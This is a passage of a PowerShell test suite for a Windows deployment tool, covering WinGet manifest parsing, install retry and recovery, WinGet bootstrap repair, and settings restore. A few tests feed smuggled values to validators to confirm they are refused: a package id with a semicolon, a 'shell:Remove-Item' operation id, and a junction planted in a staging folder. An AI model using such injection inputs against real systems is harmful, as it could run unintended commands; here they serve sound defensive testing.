    Assert-True ((Test-WdaDownloadEligible $p $cfg $st @{ Cache = 'C:\Deploy Data\cache' }) -match 'characters') 'a cache path WinGet arguments cannot carry'
    Assert-Equal ((Get-WdaDownloadArguments $p 'C:\x\cache\winget_git.git.partial') -join ' ') 'download --id Git.Git --exact --source winget --version 2.56.1 --scope machine --download-directory C:\x\cache\winget_git.git.partial --skip-dependencies --accept-package-agreements --accept-source-agreements --disable-interactivity' 'the same version and scope as winget install'
    $threw = $false; try { [void] (Invoke-WdaWinGet @('download', '--download-directory', 'C:\x y\z')) } catch { $threw = $_.Exception.Message -match 'unsafe' }
    Assert-True $threw 'a path with a space is refused as a WinGet argument'
}

# ------------------------------------------------------------------------------------------------
# Engine 1.8.0: WinGet's merged manifest (real samples written by "winget download" 1.30, see tests\powershell\fixtures\winget-manifests)
# ------------------------------------------------------------------------------------------------

$script:ManifestDir = Join-Path $PSScriptRoot 'fixtures\winget-manifests'

$tests['engine 1.8.0: manifest samples: 7-Zip and Notepad++ (wix), Git (inno), VC++ (burn), Windows Terminal (msix with dependencies)'] = {
    $m = Read-WdaInstallerManifest (Join-Path $script:ManifestDir '7zip-wix.yaml')
    Assert-Equal "$($m.Valid) $($m.PackageIdentifier) $($m.PackageVersion) $($m.InstallerType) $($m.Scope) $($m.HasDependencies) $($m.InstallerCount)" 'True 7zip.7zip 26.06 wix machine False 1' '7-Zip'
    Assert-Equal $m.Sha256 '6DC822569E777D9A3ECD5FFCBC22B55600AF87E6C5D9810A64E8566CF5A4AF9F' 'hash'
    $g = Read-WdaInstallerManifest (Join-Path $script:ManifestDir 'git-inno.yaml')
    Assert-Equal "$($g.InstallerType) $($g.Scope) $($g.PackageVersion)" 'inno user 2.56.1' 'Git'
    $v = Read-WdaInstallerManifest (Join-Path $script:ManifestDir 'vcredist-burn.yaml')
    Assert-Equal "$($v.Valid) $($v.InstallerType) $($v.PackageIdentifier)" 'True burn Microsoft.VCRedist.2015+.x64' 'VC++ redistributable'
    $n = Read-WdaInstallerManifest (Join-Path $script:ManifestDir 'notepadplusplus-wix.yaml')
    Assert-Equal "$($n.Valid) $($n.InstallerType)" 'True wix' 'Notepad++'
    $t = Read-WdaInstallerManifest (Join-Path $script:ManifestDir 'windowsterminal-msix.yaml')
    Assert-Equal "$($t.Valid) $($t.InstallerType) $($t.HasDependencies) $($t.Scope)" 'True msix True user' 'Windows Terminal'
    # WinGet's folder names, as WinGet 1.30 created them on the development computer (winget download only).
    $root = Get-WdaWinGetTempRoot
    Assert-Equal (Split-Path -Leaf (Get-WdaWinGetStagePath $v.PackageIdentifier $v.PackageVersion)) 'Microsoft.VCRedist.2015+.x64.14.52.37029.0' 'VC++ folder'
    Assert-Equal (Split-Path -Leaf (Get-WdaWinGetStagePath $n.PackageIdentifier $n.PackageVersion)) 'Notepad++.Notepad++.8.9.9.1' 'Notepad++ folder'
    Assert-Equal (Split-Path -Parent (Get-WdaWinGetStagePath $m.PackageIdentifier $m.PackageVersion)) $root 'directly in WinGet''s temp folder'
    Assert-Equal "$(Get-WdaWinGetStagePath '..\Windows' '1.0')|$(Get-WdaWinGetStagePath '7zip.7zip' '..\..')|$(Get-WdaWinGetStagePath '7zip.7zip' '')" '||' 'nothing that is not a plain WinGet path part'
}

$tests['engine 1.8.0: manifest edge cases: root-level defaults, several installers, archives, missing hash; staging never follows a link'] = {
    Reset-Sim @()
    $dir = Join-Path ([IO.Path]::GetTempPath()) ("wda-test-manifest-" + [Guid]::NewGuid().ToString('N'))
    New-Item -ItemType Directory -Path $dir | Out-Null
    $w = { param($name, $text) $f = Join-Path $dir $name; [IO.File]::WriteAllText($f, $text); $f }
    $sha = 'ab' * 32
    $root = & $w 'root.yaml' "PackageIdentifier: Vendor.Root`nPackageVersion: 2.0`nInstallerType: inno`nInstallers:`n- Architecture: x64`n  InstallerSha256: $sha`nManifestType: merged`n"
    $m = Read-WdaInstallerManifest $root
    Assert-Equal "$($m.Valid) $($m.InstallerType)" 'True inno' 'the root InstallerType is the default'
    $two = & $w 'two.yaml' "PackageIdentifier: V.T`nInstallers:`n- Architecture: x64`n  InstallerType: exe`n  InstallerSha256: $sha`n- Architecture: x86`n  InstallerType: exe`n  InstallerSha256: $sha`n"
    Assert-True ((Read-WdaInstallerManifest $two).Reason -match '2 installers') 'exactly one installer'
    $zip = & $w 'zip.yaml' "PackageIdentifier: V.Z`nInstallers:`n- InstallerType: zip`n  NestedInstallerType: exe`n  NestedInstallerFiles:`n  - RelativeFilePath: setup.exe`n  InstallerSha256: $sha`n"
    Assert-Equal (Read-WdaInstallerManifest $zip).NestedInstallerType 'exe' 'archive with its nested installer type'
    $nohash = & $w 'nohash.yaml' "PackageIdentifier: V.H`nInstallers:`n- InstallerType: msi`n"
    Assert-True ((Read-WdaInstallerManifest $nohash).Reason -match 'SHA-256') 'a manifest without the hash is not usable'
    # A link where WinGet's package folder would be: nothing is written through it.
    $target = Join-Path $dir 'elsewhere'; New-Item -ItemType Directory -Path $target | Out-Null
    New-Item -ItemType Directory -Path $script:Sim.WinGetTemp -Force | Out-Null
    $link = Join-Path $script:Sim.WinGetTemp 'Vendor.Link.1.0'
    cmd /c mklink /J "$link" "$target" | Out-Null
    $inst = & $w 'setup.msi' 'MZ'
    $st = Copy-WdaToWinGetStage @{ packageIdentifier = 'Vendor.Link'; version = '1.0'; sha256 = $sha.ToUpperInvariant(); installer = $inst }
    Assert-True (-not $st.Ok -and $st.Reason -match 'link') "refused: $($st.Reason)"
    Assert-Equal @(Get-ChildItem -LiteralPath $target).Count 0 'nothing written through the link'
    [IO.Directory]::Delete($link)
    $ok = Copy-WdaToWinGetStage @{ packageIdentifier = 'Vendor.Fine'; version = '1.0'; sha256 = $sha.ToUpperInvariant(); installer = $inst }
    Assert-True ($ok.Ok -and (Split-Path -Leaf $ok.Path) -ceq $sha -and (Test-Path -LiteralPath $ok.Path)) "staged as WinGet names it (lower-case SHA-256): $($ok.Path)"
    Remove-Item -LiteralPath $dir -Recurse -Force
    Remove-Item -LiteralPath $script:Sim.WinGetTemp -Recurse -Force
}

$tests['continue after a failure off: the queue stops, the rest stays outstanding, resume finishes it'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Bad' 'hash'), (New-SimPackage 'Git.Git'), (New-SimPackage '7zip.7zip'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ retry = @{ continueAfterFailure = $false }; integrityRetryMinutes = 0 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'outcome'
    $r = Get-Result $c
    Assert-Equal "$((Get-Pkg $r 'Git.Git').status) $((Get-Pkg $r '7zip.7zip').status)" 'Pending Pending' 'not attempted'
    Assert-Equal @($r.outstanding).Count 3 'all three outstanding'
    $rr = Invoke-WdaRetry $c -PendingOnly -RequestedBy 'PC\Tech'
    Assert-Equal "$($rr.Outcome) $(@($rr.Accepted).Count)" 'Accepted 2' 'resume reopens the unfinished ones only'
    [void] (Invoke-Logons $c)
    $r = Get-Result $c
    Assert-Equal "$((Get-Pkg $r 'Git.Git').status) $((Get-Pkg $r '7zip.7zip').status) $((Get-Pkg $r 'Vendor.Bad').status)" 'Succeeded Succeeded Failed' 'resumed; the permanent failure is untouched'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'not retried'
}

$tests['automatic retry off: one attempt, then a technician retry succeeds'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Once' 'fail-once'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ retry = @{ automatic = $false } }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'no automatic retry'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'one attempt'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.Once').lifecycle 'FailedRetryable' 'retryable'
    Assert-Equal (Invoke-WdaRetry $c -AllFailed).Outcome 'Accepted' 'technician retry'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'succeeds'
}

$tests['recovery: retry one failed application; successful ones are not repeated; history kept'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage 'Vendor.Down' 'fail'), (New-SimPackage '7zip.7zip'))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    Assert-True (Test-Marker $c) 'finished with failures'
    $script:Sim.Packages[1].Behavior = 'ok'     # the technician fixed the cause
    $r = Invoke-WdaRetry $c -Operations @('app:winget:vendor.down') -RequestedBy 'PC\Tech'
    Assert-Equal $r.Outcome 'Accepted' 'accepted'
    Assert-True (-not (Test-Marker $c)) 'marker removed while the stage runs again'
    Assert-True (@(Get-ChildItem -LiteralPath (Join-Path $c.dataRoot 'Applications\history') -Filter 'result-*.json').Count -eq 1) 'previous result archived'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'now complete'
    Assert-Equal "$($script:Sim.Packages[0].InstallCalls) $($script:Sim.Packages[2].InstallCalls)" '1 1' 'no successful operation repeated'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Down'
    Assert-Equal "$($p.manualRetries) $($p.totalAttempts) $($p.attempts)" '1 3 1' 'fresh budget, total kept'
    Assert-True (@($p.history | Where-Object { $_.trigger -eq 'manual' -and $_.message -match 'PC\\Tech' }).Count -eq 1) 'manual retry in the history'
    Assert-Equal @((Get-Result $c).recoveries).Count 1 'recovery recorded'
    Save-Result $c 'phase5-recovered'
}

$tests['recovery: refuses deselected, manual, installed, invalid and unknown operations; permanent needs -IncludePermanent'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage 'Vendor.Hash' 'hash'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{
        integrityRetryMinutes = 0
        manual = @(@{ key = 'catalog:rustdesk'; displayName = 'RustDesk'; instructions = 'Install it from the publisher.'; url = 'https://rustdesk.com/' })
        deselected = @(@{ key = 'winget:mozilla.firefox'; packageIdentifier = 'Mozilla.Firefox'; source = 'winget'; displayName = 'Firefox' }) }
    [void] (Invoke-Logons $c)
    $ops = @('app:winget:git.git', 'app:winget:mozilla.firefox', 'catalog:rustdesk', 'app:winget:vendor.hash', 'app:winget:Bad;Pkg', 'app:winget:not.inplan', 'shell:Remove-Item')
    $r = Invoke-WdaRetry $c -Operations $ops
    Assert-Equal $r.Outcome 'Refused' 'nothing reopened'
    $why = @{}; foreach ($x in $r.Refused) { $why[$x.operationId] = $x.reason }
    Assert-True ($why['app:winget:git.git'] -match 'already installed') 'installed'
    Assert-Equal $why['app:winget:mozilla.firefox'] 'explicitly deselected for this deployment' 'deselection respected (exact reason)'
    Assert-True ($why['app:catalog:rustdesk'] -match 'not a valid operation id') 'manual entry'
    Assert-True ($why['app:winget:vendor.hash'] -match 'IncludePermanent') 'permanent'
    Assert-True ($why['app:winget:bad;pkg'] -match 'not a valid operation id') 'invalid id'
    Assert-True ($why['app:winget:not.inplan'] -match 'not part of this deployment') 'unknown'
    Assert-True ($why['app:shell:remove-item'] -match 'not a valid operation id') 'no arbitrary input'
    Assert-Equal "$($script:Sim.Packages[0].InstallCalls) $($script:Sim.Packages[1].InstallCalls)" '1 1' 'nothing ran'
    $r = Invoke-WdaRetry $c -Operations @('app:winget:vendor.hash') -IncludePermanent
    Assert-Equal $r.Outcome 'Accepted' 'explicit technician override'
    [void] (Invoke-Logons $c)
    Assert-Equal $script:Sim.Packages[1].InstallCalls 2 'retried once more with the same checks'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.Hash').lifecycle 'FailedPermanent' 'the hash check still applies'
}

$tests['recovery: a dependent application is retried together with its failed dependency, in order'] = {
    Reset-Sim @((New-SimPackage 'Microsoft.VCRedist.2015+.x64' 'fail'), (New-SimPackage 'Vendor.NeedsRuntime' -After @('winget:microsoft.vcredist.2015+.x64')))
    $c = New-AppTestConfig $script:Sim.Packages
    [void] (Invoke-Logons $c)
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.NeedsRuntime').lifecycle 'BlockedByDependency' 'blocked'
    $script:Sim.Packages[0].Behavior = 'ok'
    $script:Sim.Order = @()
    $r = Invoke-WdaRetry $c -Operations @('app:winget:vendor.needsruntime')
    Assert-Equal (@($r.Accepted) -join ',') 'app:winget:vendor.needsruntime,app:winget:microsoft.vcredist.2015+.x64' 'dependency reopened too'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'both installed'
    Assert-Equal ($script:Sim.Order -join ',') 'Microsoft.VCRedist.2015+.x64,Vendor.NeedsRuntime' 'dependency first'
}

$tests['recovery: never runs while the engine runs; no state means nothing to retry'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    Assert-Equal (Invoke-WdaRetry $c -AllFailed).Outcome 'NoState' 'no state'
    $job = Start-MutexHolder $c.mutexName
    try {
        Assert-Equal (Invoke-WdaRetry $c -AllFailed).Outcome 'Busy' 'refused while running'
    } finally { $job | Stop-Job -PassThru | Remove-Job -Force }
}

$tests['a real engine 1.1.0 configuration (Phase 4.3 generator, no retry block) runs under StrictMode with safe defaults'] = {
    $src = Join-Path $PSScriptRoot '..\fixtures\applications\engine-1.1.0-config.json'
    $raw = Get-Content -LiteralPath $src -Raw | ConvertFrom-Json
    $sims = @($raw.packages | ForEach-Object {
        $sp = New-SimPackage $_.packageIdentifier -Source $_.source -Method $(if ($_.PSObject.Properties['method']) { [string] $_.method } else { '' })
        if ($_.PSObject.Properties['portable'] -and $_.portable) { $sp.Portable = @{ executable = [string] $_.portable.executable; shortcut = [string] $_.portable.shortcut }; $sp.PortableFiles = @(([string] $_.portable.executable) -replace '\*', '-1.0') }
        $sp
    })
    Reset-Sim $sims
    $root = Join-Path ([IO.Path]::GetTempPath()) ("wda-test-" + [Guid]::NewGuid().ToString('N'))
    New-Item -ItemType Directory -Path $root -Force | Out-Null
    Copy-Item -LiteralPath $src -Destination (Join-Path $root 'applications-config.json')
    $c = Get-WdaConfig (Join-Path $root 'applications-config.json')
    Assert-Equal "$($c.engineVersion) $($c.ContainsKey('retry'))" '1.1.0 False' 'a genuine 1.1.0 configuration'
    $c.dataRoot = $root
    $c.mutexName = "Local\wda-test-$([Guid]::NewGuid().ToString('N'))"
    $c.coordination.windowsUpdate.enabled = $false
    Set-StrictMode -Version 2.0
    try { $o = Invoke-Logons $c } finally { Set-StrictMode -Off }
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'finishes (RustDesk is a manual follow-up)'
    $r = Get-Result $c
    Assert-Equal "$($r.retryPolicy.automatic) $($r.retryPolicy.maxAttempts) $($r.retryPolicy.baseDelaySeconds)" 'True 2 60' 'engine defaults with the configured attempt limit'
    Assert-Equal @($r.packages | Where-Object { $_.status -notin 'Succeeded', 'RequiresInteraction' }).Count 0 'every package installed'
    Assert-True (@($r.packages).Count -ge 10) "the real plan ($(@($r.packages).Count) operations)"
}

$tests['documented example: 20 applications, 18 succeed, one recovers on automatic retry, one needs a technician'] = {
    $ids = @(1..18 | ForEach-Object { New-SimPackage ("Vendor.App{0:D2}" -f $_) })
    $flaky = New-SimPackage 'Vendor.FlakyDownload' 'fail-once'
    $down = New-SimPackage 'Vendor.MirrorDown' 'fail'
    Reset-Sim (@($ids[0..8]) + @($flaky) + @($ids[9..17]) + @($down))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxAttemptsPerPackage = 3 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'automatic phase'
    $r = Get-Result $c
    Assert-Equal "$($r.counts.succeeded) $($r.counts.failed)" '19 1' '18 + the one that recovered; one failed'
    Assert-Equal (Get-Pkg $r 'Vendor.FlakyDownload').attempts 2 'recovered on the second attempt'
    Assert-Equal "$((Get-Pkg $r 'Vendor.MirrorDown').attempts) $((Get-Pkg $r 'Vendor.MirrorDown').lifecycle)" '3 FailedRetryable' 'budget used up'
    Assert-Equal ($script:Sim.Waits -join ',') '60,120' 'backoff: one 60 s wait (both first retries were due together), then 120 s'
    Save-Result $c 'phase5-example-before'
    $down.Behavior = 'ok'                            # the mirror is back / the technician fixed the cause
    Assert-Equal (Invoke-WdaRetry $c -AllFailed -RequestedBy 'SHOP\Technician').Outcome 'Accepted' 'technician retry'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'all 20 installed'
    Assert-Equal (@($script:Sim.Packages | Where-Object { $_.InstallCalls -gt 1 } | ForEach-Object { $_.Id }) -join ',') 'Vendor.FlakyDownload,Vendor.MirrorDown' 'only the two failing apps ran more than once'
    Save-Result $c 'phase5-example-after'
}

$tests['stale install lock (owner process gone) is taken over at once; a live lock is not'] = {
    Reset-Sim
    $root = Join-Path ([IO.Path]::GetTempPath()) ("wda-test-" + [Guid]::NewGuid().ToString('N'))
    $p = Get-WdbCoordinationPaths $root
    New-Item -ItemType Directory -Path $p.Dir -Force | Out-Null
    [IO.File]::WriteAllText($p.Lock, '{"owner":"Applications","pid":999999,"sinceUtc":"2026-10-19T00:00:00Z"}')
    $l = Enter-WdbInstallLock $root 'Applications' 60
    try {
        Assert-True ($null -ne $l) 'stale lock file taken over'
        Assert-Equal $script:Sim.LockPolls 0 'without waiting'
        Assert-True ((Get-WdbInstallLockOwner $root) -match "`"pid`":$PID") 'new owner recorded'
        Assert-Equal (Enter-WdbInstallLock $root 'Other' 0) $null 'a live lock is respected'
    } finally { Exit-WdbInstallLock $l }
}

# ------------------------------------------------------------------------------------------------
# Bootstrap
# ------------------------------------------------------------------------------------------------

$tests['bootstrap: healthy WinGet is left alone'] = {
    Reset-Sim
    $b = Invoke-WgbBootstrap -AllowRegister $true -AllowOnlineRepair $true
    Assert-Equal $b.Status 'Healthy' 'status'
    Assert-Equal "$($script:Sim.RegisterCalls)/$($script:Sim.OfflineInstalls)/$($script:Sim.OnlineRepairs)" '0/0/0' 'no repair action'
}

$tests['bootstrap: Check mode never repairs'] = {
    Reset-Sim
    $script:Sim.WinGetHealthy = $false
    $b = Invoke-WgbBootstrap -CheckOnly
    Assert-Equal $b.Status 'NeedsRepair' 'status'
    Assert-Equal $script:Sim.RegisterCalls 0 'no registration'
}

$tests['bootstrap: SYSTEM is unsupported'] = {
    Reset-Sim
    $script:Sim.IsSystem = $true
    $b = Invoke-WgbBootstrap
    Assert-Equal $b.Status 'Unsupported' 'status'
    Assert-True ($b.Message -match 'SYSTEM') 'message'
}

$tests['bootstrap: outdated WinGet is not accepted as healthy'] = {
    Reset-Sim
    $script:Sim.WinGetVersion = '1.2.10271'
    $script:Sim.RegisterFixes = $false
    $b = Invoke-WgbBootstrap -AllowRegister $true
    Assert-Equal $b.Status 'Failed' 'status'
    Assert-True ($b.Message -match 'older than') "message: $($b.Message)"
}

$tests['bootstrap: registration fails, signed offline package repairs'] = {
    Reset-Sim
    $script:Sim.WinGetHealthy = $false
    $script:Sim.RegisterThrows = $true
    $script:Sim.Offline = @{ Bundle = 'C:\offline\Microsoft.DesktopAppInstaller_8wekyb3d8bbwe.msixbundle'; Dependencies = @('C:\offline\Microsoft.VCLibs.x64.appx') }
    $b = Invoke-WgbBootstrap -AllowRegister $true -OfflinePath 'C:\offline'
    Assert-Equal $b.Status 'Repaired' 'status'
    Assert-Equal $b.Method 'offline package' 'method'
}

$tests['bootstrap: unsigned offline package is never installed'] = {
    Reset-Sim
    $script:Sim.WinGetHealthy = $false
    $script:Sim.RegisterFixes = $false
    $script:Sim.SignatureValid = $false
    $script:Sim.Offline = @{ Bundle = 'C:\offline\Microsoft.DesktopAppInstaller.msixbundle'; Dependencies = @() }
    $b = Invoke-WgbBootstrap -AllowRegister $true -OfflinePath 'C:\offline'
    Assert-Equal $b.Status 'Failed' 'status'
    Assert-Equal $script:Sim.OfflineInstalls 0 'not installed'
    Assert-True (($b.Steps -join ' ') -match 'no valid Microsoft signature') 'reason recorded'
}

$tests['bootstrap: online repair only when allowed'] = {
    Reset-Sim
    $script:Sim.WinGetHealthy = $false
    $script:Sim.RegisterFixes = $false
    $b = Invoke-WgbBootstrap -AllowRegister $true -AllowOnlineRepair $false
    Assert-Equal $b.Status 'Failed' 'not allowed'
    Assert-Equal $script:Sim.OnlineRepairs 0 'no online repair'
    $b = Invoke-WgbBootstrap -AllowRegister $true -AllowOnlineRepair $true
    Assert-Equal $b.Status 'Repaired' 'allowed'
    Assert-Equal $b.Method 'online repair' 'method'
}

# ------------------------------------------------------------------------------------------------
# Phase 6: settings restore after installation (WdbMigration.ps1 library, simulated profile)
# ------------------------------------------------------------------------------------------------

function Get-WdbEnvironment { $script:Wdb.Env }
function Get-WdbOsInfo { @{ osName = 'Microsoft Windows 11 Pro'; osVersion = '10.0.26100'; osBuild = '26100'; displayVersion = '24H2'; architecture = 'x64' } }
function Test-WdbProcessRunning { param([string] $Name) $Name -in $script:Wdb.Running }
# The applications are "present" for the restore library once the simulated WinGet installed them.
function Get-WdbUninstallEntries {
    $out = @()
    foreach ($p in $script:Sim.Packages) { if ($p.Installed -and $script:Wdb.Names.ContainsKey($p.Id)) { $out += , @{ Hive = 'HKCU'; View = '64'; KeyName = $p.Id; Values = @{ DisplayName = $script:Wdb.Names[$p.Id]; DisplayVersion = '1.0' } } } }
    $out
}
function Get-WdaBackupCandidates { param([hashtable] $Config, [string] $FolderName) @($script:Wdb.Candidates | ForEach-Object { Join-Path $_ $FolderName }) + @(Join-Path (Join-Path $Config.dataRoot 'Backup\incoming') $FolderName) }
function Protect-WdaBackupFolder { param([string] $Path) $script:Wdb.Protected += $Path }

<# A synthetic old profile -> backup (VS Code, Git, Notepad++), then an empty new profile. #>
function New-Phase6Backup {
    $root = Join-Path ([IO.Path]::GetTempPath()) ("wda-test-p6-" + [Guid]::NewGuid().ToString('N'))
    $mk = { param([string] $Profile0) @{ USERPROFILE = $Profile0; APPDATA = "$Profile0\AppData\Roaming"; LOCALAPPDATA = "$Profile0\AppData\Local"; DOCUMENTS = "$Profile0\Documents"; PROGRAMFILES = "$root\pf"; PROGRAMFILESX86 = "$root\pf86"; PROGRAMDATA = "$root\pd"; USERNAME = 'Alex' } }
    $script:Wdb = @{ Env = (& $mk "$root\old"); Running = @(); Candidates = @("$root\usb\WindowsDeployment\backups"); Protected = @()
                     Names = @{ 'Microsoft.VisualStudioCode' = 'Microsoft Visual Studio Code (User)'; 'Notepad++.Notepad++' = 'Notepad++ (64-bit x64)' } }
    $w = { param([string] $Rel, [string] $Text) $f = Join-Path $script:Wdb.Env.USERPROFILE $Rel; New-Item -ItemType Directory -Path (Split-Path -Parent $f) -Force | Out-Null; [IO.File]::WriteAllText($f, $Text) }
    & $w 'AppData\Roaming\Code\User\settings.json' '{ "editor.fontSize": 15 }'
    & $w '.gitconfig' "[user]`n`tname = Alex`n"
    & $w 'AppData\Roaming\Notepad++\stylers.xml' '<NotepadPlus/>'
    New-Item -ItemType Directory -Path "$root\usb\WindowsDeployment\backups" -Force | Out-Null
    $b = New-WdbBackup @(Get-WdbBackupPlan @('vscode', 'git', 'notepadpp')) "$root\usb\WindowsDeployment\backups"
    $script:Wdb.Env = & $mk "$root\new"
    New-Item -ItemType Directory -Path $script:Wdb.Env.APPDATA, $script:Wdb.Env.LOCALAPPDATA -Force | Out-Null
    return $b
}

function Get-Phase6Overrides {
    param($Backup, [string[]] $Adapters = @('vscode', 'git'), [string] $Conflict = 'keepExisting')
    $after = @{ vscode = @('winget:microsoft.visualstudiocode'); git = @(); notepadpp = @('winget:notepad++.notepad++') }
    @{
        engineVersion = '1.3.0'; maxAttemptsPerPackage = 3
        retry = @{ automatic = $true; continueAfterFailure = $true; baseDelaySeconds = 60; maxDelaySeconds = 900; jitterRatio = 0.2; maxNetworkDeferrals = 6 }
        settingsRestore = @{ backupId = $Backup.Manifest.backupId; manifestSha256 = $Backup.ManifestSha256; folderName = $Backup.FolderName
                             adapters = @($Adapters | ForEach-Object { @{ id = $_; name = $_; conflict = $Conflict; after = @($after[$_]); installExtensions = $false } }) }
        migration = @{ inventoryId = '0123456789abcdef'; applications = @(
            @{ inventoryId = 'app-000000000001'; displayName = 'Visual Studio Code'; decision = 'restore'; key = 'winget:microsoft.visualstudiocode' },
            @{ inventoryId = 'app-000000000002'; displayName = 'Contoso Field Tool'; decision = 'manual'; key = '' },
            @{ inventoryId = 'app-000000000003'; displayName = 'Old Game'; decision = 'exclude'; key = '' },
            @{ inventoryId = 'app-000000000004'; displayName = 'Maybe Later'; decision = 'optional'; key = 'winget:example.later' }) }
    }
}

function Get-Settings { param($Result, [string] $Id) @($Result.settings | Where-Object { $_.id -eq $Id })[0] }
function Get-Restoration { param([hashtable] $Config) Get-Content -LiteralPath (Join-Path $Config.dataRoot 'Applications\restoration.json') -Raw | ConvertFrom-Json }

$tests['Phase 6: settings are restored after their application is installed, verified, and reported'] = {
    Reset-Sim @((New-SimPackage 'Microsoft.VisualStudioCode'))
    $b = New-Phase6Backup
    $c = New-AppTestConfig -Packages $script:Sim.Packages -Overrides (Get-Phase6Overrides $b)
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' "outcome $($o -join ',')"
    $r = Get-Result $c
    Assert-Equal (Get-Settings $r 'vscode').restoreOutcome 'ConfigurationRestored' 'vscode restored'
    Assert-Equal (Get-Settings $r 'vscode').operationId 'settings:vscode' 'stable operation id'
    Assert-Equal (Get-Settings $r 'git').restoreOutcome 'ConfigurationRestored' 'git restored (no application needed)'
    Assert-Equal ([IO.File]::ReadAllText((Join-Path $script:Wdb.Env.APPDATA 'Code\User\settings.json'))) '{ "editor.fontSize": 15 }' 'file restored into the new profile'
    Assert-Equal $r.settingsBackup.status 'Staged' 'backup staged'
    Assert-True (Test-Path (Join-Path $c.dataRoot "Backup\$($b.Manifest.backupId)\backup-manifest.json")) 'staged under the data root'
    Assert-True (@($script:Wdb.Protected).Count -ge 1) 'staged copy restricted'
    $x = Get-Restoration $c
    Assert-Equal $x.format 'windows-deployment-builder/restoration-result' 'restoration result'
    Assert-Equal (@($x.applications | ForEach-Object { "$($_.displayName)=$($_.outcome)" }) -join ';') 'Visual Studio Code=InstalledSuccessfully;Contoso Field Tool=ManualActionRequired;Old Game=SkippedByUser;Maybe Later=SkippedByUser' 'application outcomes'
    Assert-Equal (@($x.settings | ForEach-Object { "$($_.adapterId)=$($_.outcome)" }) -join ';') 'git=ConfigurationRestored;vscode=ConfigurationRestored' 'settings outcomes'
    Save-Result $c 'phase6-restored'
    if ($ResultOut) { Copy-Item -LiteralPath (Join-Path $c.dataRoot 'Applications\restoration.json') -Destination (Join-Path $ResultOut 'restoration-phase6.json') -Force }
}

$tests['Phase 6: settings of an application that failed are blocked, then restored after RetryFailed'] = {
    Reset-Sim @((New-SimPackage 'Microsoft.VisualStudioCode' 'fail'))
    $b = New-Phase6Backup
    $c = New-AppTestConfig -Packages $script:Sim.Packages -Overrides (Get-Phase6Overrides $b)
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFailures' 'application failed'
    $r = Get-Result $c
    $s = Get-Settings $r 'vscode'
    Assert-Equal "$($s.status)/$($s.restoreOutcome)/$($s.lifecycle)" 'Skipped/BlockedByDependency/BlockedByDependency' 'blocked by its application'
    Assert-True (-not (Test-Path (Join-Path $script:Wdb.Env.APPDATA 'Code'))) 'nothing restored for a missing application'
    Assert-True (@($r.outstanding | Where-Object { $_.operationId -eq 'settings:vscode' }).Count -eq 1) 'outstanding for the recovery tool'
    $script:Sim.Packages[0].Behavior = 'ok'
    $rr = Invoke-WdaRetry $c -AllFailed -RequestedBy 'TEST\Tech'
    Assert-Equal (($rr.Accepted | Sort-Object) -join ',') 'app:winget:microsoft.visualstudiocode,settings:vscode' 'application and its settings reopened'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'recovered'
    Assert-Equal (Get-Settings (Get-Result $c) 'vscode').restoreOutcome 'ConfigurationRestored' 'restored after the retry'
    Assert-Equal (Get-Settings (Get-Result $c) 'git').totalAttempts 1 'git settings were not restored again'
}

$tests['Phase 6: a missing backup becomes a manual action with instructions; it is restored once supplied'] = {
    Reset-Sim @((New-SimPackage 'Microsoft.VisualStudioCode'))
    $b = New-Phase6Backup
    $script:Wdb.Candidates = @()
    $c = New-AppTestConfig -Packages $script:Sim.Packages -Overrides (Get-Phase6Overrides $b)
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'follow-up, not a failure and not a silent success'
    $s = Get-Settings (Get-Result $c) 'vscode'
    Assert-Equal "$($s.status)/$($s.restoreOutcome)" 'RequiresInteraction/WaitingForBackup' 'waiting for the backup'
    Assert-True ($s.message -match 'WindowsDeployment\\backups\\' -and $s.message -match 'RestoreSettings') 'instructions'
    Assert-Equal (Get-Result $c).settingsBackup.status 'NotFound' 'not found'
    $incoming = Join-Path $c.dataRoot 'Backup\incoming'
    New-Item -ItemType Directory -Path $incoming -Force | Out-Null
    Copy-Item -LiteralPath $b.Path -Destination (Join-Path $incoming $b.FolderName) -Recurse
    $rr = Invoke-WdaRetry $c -Operations @('settings:vscode', 'settings:git') -RequestedBy 'TEST\Tech'
    Assert-Equal $rr.Outcome 'Accepted' 'reopened'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'restored'
    Assert-Equal $script:Sim.Packages[0].InstallCalls 1 'the application was not installed again'
    $re = Invoke-WdaRetry $c -Operations @('settings:vscode')
    Assert-True ($re.Refused[0].reason -match 'already restored') 'a restored operation is never repeated'
}

$tests['Phase 6: a backup that does not match the pinned hash is rejected and never restored'] = {
    Reset-Sim @((New-SimPackage 'Microsoft.VisualStudioCode'))
    $b = New-Phase6Backup
